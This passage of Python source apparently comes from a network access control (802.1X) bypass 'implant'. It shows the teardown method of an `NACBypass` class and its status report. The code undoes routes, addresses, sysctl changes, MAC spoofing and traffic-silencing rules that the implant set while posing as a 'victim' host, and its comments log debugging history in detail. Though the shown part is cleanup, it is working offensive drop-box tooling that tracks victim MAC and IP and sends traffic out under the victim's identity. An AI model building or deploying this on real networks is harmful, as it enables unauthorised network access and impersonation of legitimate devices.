        # the harm `_adopt_displaced` exists to prevent -- manufactured
        # by the guard added to prevent it. An exit status is a
        # statement about a command; what is in the table is a question
        # for the table.
        #
        # **Unreachable in production today, and kept anyway.** Checked:
        # `main.py` builds `NACBypass` at two places and each calls
        # `start()` once, `_run_sequence` calls `configure_network`
        # once, so the list holds at most one gateway in the field and
        # this loop has nothing to do. It is here because the filter
        # that reads the list is general, and a filter wider than the
        # teardown that undoes it is exactly how a route becomes
        # invisible residue. Saying which half is live is better than
        # letting the two drift.
        #
        # Before the bridge bounce below, deliberately: after it every
        # route on the bridge is gone and every gateway would read as
        # residue.
        for gateway in list(self._routes_taken):
            if gateway == self._route_taken:
                continue        # named above, and its refusal recorded
            _run_quiet(f"ip route del default via {gateway} "
                       f"dev {self.bridge}")
            if self._routes_a_default_through(gateway):
                self._teardown_left.append(
                    "the default route this rung added through %s via %s is "
                    "still in the main table" % (self.bridge, gateway))
            else:
                self._routes_taken.remove(gateway)
        if self._address_taken:
            if _run_quiet(
                    f"ip addr del {self._address_taken} dev {self.bridge}"):
                self._address_taken = None
            else:
                self._teardown_left.append(
                    "%s -- the host's own address -- is still on %s"
                    % (self._address_taken, self.bridge))
        # Restore bridge-nf-call-iptables to **what it was**, not to the
        # transparent-bridging default: an operator who had it on had it
        # turned off by this line, on every rung-4 attempt including the
        # refused ones. Unreadable at the time it was raised means
        # nothing is written back, which is the same rule the IPv6
        # setting above follows.
        if self._bridge_nf_was is not None:
            # **And its answer is read, like the four above.** This was
            # the one restoring step in `stop()` with no record of any
            # kind: `_run_quiet`'s bool discarded, the field zeroed, and
            # not even a warning -- on a device where `sysctl` may not
            # be installed at all, which `_run_quiet`'s own docstring
            # names. An operator who had `bridge-nf-call-iptables` on
            # kept this rung's value for ever, and the rule two screens
            # up is "a teardown puts a setting back, it does not choose
            # one".
            if _run_quiet("sysctl -w net.bridge.bridge-nf-call-iptables=%s"
                          % self._bridge_nf_was):
                self._bridge_nf_was = None
            else:
                self._teardown_left.append(
                    "net.bridge.bridge-nf-call-iptables is still this "
                    "rung's value and not the %r it had"
                    % self._bridge_nf_was)
        try:
            from pathlib import Path
            state = Path("/tmp/.raccoon_bridge_nf_state")
            if state.exists():
                state.unlink()
        except Exception:
            pass

        if self._mac_taken:
            # The address the bridge had when this sequence changed it,
            # and **only** when it changed it: `implant_mac` is the
            # upstream NIC's and a bridge takes the lowest of its ports',
            # so writing that was a change of its own -- on the refusal
            # path, where nothing had been changed at all.
            # **What this bounce is about to delete, before it runs.**
            # The third destructive command in this file and the only
            # one without the read-then-merge its two siblings have
            # (`start()` "before the bounce that deletes it", and
            # `configure_network` "what `ip route replace` is about to
            # delete"). `ip link set <bridge> down` removes every route
            # whose device is the bridge -- measured, and `up` brings
            # back only the connected one -- so a **second** `stop()`
            # bounced the link with `_route_displaced` already emptied
            # by the first one's successful replay, deleted the host's
            # own default again, replayed nothing, and answered
            # `torn-down` with "has been torn down" on the one durable
            # record of an irreversible move. That path is reachable
            # whenever the first stop failed and left `_installed` true,
            # which is exactly what the new ledger makes happen.
            # **And not this rung's own route**, which is why this
            # goes through `_adopt_displaced`: the filter used to live
            # here alone, and the two sibling merges in
            # `apply_rewrite_rules` and `configure_network` adopted the
            # rung's route freely. See `_adopt_displaced` for the harm,
            # measured on a real bridge.
            self._adopt_displaced("stop")
            _run_quiet(f"ip link set {self.bridge} down")
            wrote = _run_quiet(
                f"ip link set dev {self.bridge} address {self._mac_taken}")
            _run_quiet(f"ip link set {self.bridge} up")
            # **The kernel's answer, and then the kernel's own reading.**
            # The write may be refused and the bridge may also have taken
            # a port's address back on its own, so the fact that settles
            # it is what sysfs says afterwards -- which `_bridge_mac`
            # already reads from one file, for the device where `ip` is
            # missing.
            now = self._bridge_mac()
            # **sysfs settles it, and `wrote` is only the fallback.**
            # The first form was `wrote and (...)`, which made the exit
            # status an independent veto -- so a refused write over a
            # bridge that already carried the right address answered
            # `failed`, `_installed` stayed true, and the operator clause
            # sent somebody to recover a device that was clean. And the
            # sentence it built read "still wearing X ... instead of X"
            # and called this implant's **own** restored address "the
            # downstream host's". Measured on a real bridge.
            if now is not None:
                back = now == self._mac_taken.lower()
            else:
                back = wrote           # sysfs unreadable: all there is
            if back:
                self._mac_taken = None
            else:
                self._teardown_left.append(
                    "%s is wearing %s and not the %s this rung took it from"
                    % (self.bridge,
                       now or "an address nothing here can read",
                       self._mac_taken))

        # **And the default routes this sequence displaced, last of the
        # three.** `ip route replace default` deleted one silently and
        # `ip link set <bridge> down` deleted every route through the
        # bridge -- so without this the teardown left the device with no
        # way off the box at all. After the bounce above and not before
        # it, because that bounce deletes them again: the first form of
        # this restored the right routes three commands too early and
        # measured as having done nothing.
        #
        # **The exit status is read.** `_run_quiet` swallows it, and two
        # whole families of spec were refused by the kernel for a year
        # of review rounds while this logged that the bridge was
        # transparent again: a route the teardown cannot put back must
        # not be one it claims to have kept, and the only way to keep
        # that promise against a printer nobody here controls is to look
        # at what the kernel said.
        kept = []
        for flag, route in self._route_displaced:
            command = ("ip %sroute replace %s"
                       % (flag + " " if flag else "", route))
            try:
                done = _run(command, check=False)
            except Exception as exc:                # pragma: no cover
                logger.warning(
                    "nac_bypass: `%s` could not be run, so this route is "
                    "not back: %s", command, exc)
                self._teardown_left.append(
                    "the route %r this sequence displaced is not back" % route)
                kept.append((flag, route))
                continue
            if done.returncode != 0:
                logger.warning(
                    "nac_bypass: the teardown could not put the route %r "
                    "back -- `%s` answered %s. That route is gone until "
                    "something else re-adds it",
                    route, command, (done.stderr or "").strip()
                    or "exit %d" % done.returncode)
                # **And it reaches the answer, not only the log.** This
                # loop is the precedent `stop()`'s own docstring cites
                # -- "a route the teardown cannot put back must not be
                # one it claims to have kept" -- and it read the exit
                # status, warned, and then cleared the whole list and
                # let `_stop_the_sequence` answer `torn-down`. So the
                # ruling was applied to the *log* here and to the
                # *answer* nowhere, and on a drop box the displaced
                # route is the host's own default: a refused replay with
                # `_route_taken` already deleted leaves the device with
                # no way off the box at all, under "has been torn down"
                # in the one durable record of an irreversible move.
                # Measured on a real kernel, and the mutation that kept
                # the list survived 141 tests.
                self._teardown_left.append(
                    "the route %r this sequence displaced is not back" % route)
                kept.append((flag, route))
        # Only the legs that replayed are forgotten, so a later stop
        # tries the rest rather than nothing.
        self._route_displaced = kept
        for device in sorted(self._keep_addr_blind):
            # **Named, because nothing can put it back.** See the
            # `_keep_addr_blind` comment in `apply_rewrite_rules`: the
            # write landed and the read did not, so this rung's `1` is
            # on that device and its original value is not knowable.
            if _keep_addr_read(device) == _GONE:
                continue
            self._teardown_left.append(
                "%s carries this rung's keep_addr_on_down=1 and its "
                "original value could not be read, so this teardown "
                "cannot put it back: %s's global IPv6 addresses now "
                "survive a link bounce they did not before"
                % (_keep_addr_path(device), device))
        if self._keep_addr_was is not None:
            # Each device back to **what it was**, which is not the same
            # value for all of them: an operator who had already raised
            # it on the bridge and not on its VLAN child is not asking a
            # teardown to level the two.
            left = {}
            for device, was in self._keep_addr_was.items():
                if was is None:
                    continue
                if _keep_addr_read(device) == _GONE:
                    # **A device that is gone carries nothing of this
                    # rung's.** Without this the ledger kept it for
                    # ever: `_keep_addr_write` answers False for a path
                    # that does not exist, so `_teardown_left` claimed a
                    # setting on a device nobody can see, `_phase` stayed
                    # `"failed"` and `_installed` stayed true -- every
                    # stop from then on answering "failed" about a VLAN
                    # child an operator or `systemd-networkd` removed
                    # between two stops. Measured.
                    #
                    # **`== _GONE` and not `is None`.** The first fix
                    # tested for `None`, which `_keep_addr_read` answers
                    # for *every* `OSError` -- so a device that is there
                    # but momentarily unreadable (`EACCES` under
                    # `ProtectKernelTunables`, `EINTR`) was dropped from
                    # the ledger as well, and the teardown answered
                    # "torn down" over a `keep_addr_on_down=1` it had
                    # written and left. That is the same lie this ledger
                    # exists to prevent, narrowed to a smaller input
                    # class instead of removed.
                    logger.info(
                        "nac_bypass: %s is gone, so this rung's setting on "
                        "it is not residue this teardown can name", device)
                    continue
                if not _keep_addr_write(device, was):
                    logger.warning(
                        "nac_bypass: %s could not be put back to %r, so this "
                        "teardown has left its own setting on %s",
                        _keep_addr_path(device), was, device)
                    # The third sibling: its answer was read and warned
                    # about and still did not reach the verdict.
                    self._teardown_left.append(
                        "%s is still this rung's setting and not the %r it "
                        "had" % (_keep_addr_path(device), was))
                    left[device] = was
            # **Only the devices that failed are kept**, which is the
            # rule the route loop below already follows. This was
            # `= None` unconditionally, so the first stop was honest --
            # `failed`, with every device named -- and then threw away
            # the record of *what to put back*; a second stop answered
            # `torn-down`, `phase: idle` and "has been torn down" over a
            # bridge and every VLAN child still carrying this rung's
            # IPv6 setting, with nothing left that could restore it.
            # Measured across two stops, and the mutation that deletes
            # this line survived 476 tests.
            self._keep_addr_was = left or None

        # Re-enable EAPOL forwarding (was not flushed from filter table)
        #
        # **Guarded, because `_go_live()` is below it.** This calls
        # `_run` directly, which raises when the binary is missing, and a
        # raise here would leave this implant's own output dropped on
        # both interfaces for good -- the state the line below exists to
        # undo. The downstream host losing EAPOL forwarding is bad; the
        # implant losing its own egress with no way back is worse.
        try:
            self.enable_eapol_forwarding()
        except Exception as exc:
            logger.error(
                "nac_bypass: EAPOL forwarding could not be re-enabled (%s), "
                "so the downstream host may not re-authenticate; the rest of "
                "the teardown continues", exc)

        # **And let this implant's own traffic out again, last of all.**
        # `_go_silent`'s four OUTPUT DROPs are in the *filter* tables,
        # which nothing above flushes -- `-t nat` is a different table --
        # so every caller of `stop()` that was not `apply_rewrite_rules`
        # left them behind: an implant whose own output was dropped on
        # both interfaces, for good, by the teardown that was meant to
        # put it back. Last rather than first because `_go_silent` exists
        # to keep traffic off the wire while the bridge is wearing the
        # host's address, and the restore of this implant's own MAC is
        # three lines above.
        self._go_live()

        if self._teardown_left:
            # **Not `idle`.** `status` reports the phase and nothing
            # else about this, so after a failed teardown it read
            # exactly like a clean one and like an object that never
            # started -- on a bridge still wearing the host's MAC and
            # its IP.
            self._phase = "failed"
            self._installed = True
            logger.error(
                "nac_bypass: the teardown could not undo %d of the things it "
                "installed, so this implant is NOT transparent: %s. The "
                "fields naming them are kept, so a later stop can try "
                "again",
                len(self._teardown_left), "; ".join(self._teardown_left))
            return
        self._phase = "idle"
        self._installed = False
        # **And the SNAT address is forgotten.** `_drop_own_nat_rules`
        # above has just removed those three rules, so leaving
        # `_snat_ip` set makes `_own_nat_rules` go on naming rules that
        # are gone -- which is the thing `_snat_rules`' own docstring
        # says that ledger exists to prevent, applied to the install
        # side instead of the teardown side.
        self._snat_ip = None
        logger.info("NAC bypass rules cleared, original MAC restored, bridge transparent")

    @property
    def status(self) -> dict:
        return {
            "phase": self._phase,
            "victim_mac": self.victim_mac,
            "victim_ip": self.victim_ip,
            "gateway_mac": self.gateway_mac,
            "gateway_ip": self.gateway_ip,
            # **What the SNAT rules name, which is not always
            # `victim_ip`.** `configure_network` may refuse the static
            # pair and take a DHCP lease, and then this is None while
            # `victim_ip` still holds the address ARP offered -- so an
            # operator reading `victim_ip` alone cannot tell whether
            # this implant's traffic leaves under the host's address or
            # under a lease of its own.
            "snat_ip": self._snat_ip,
        }
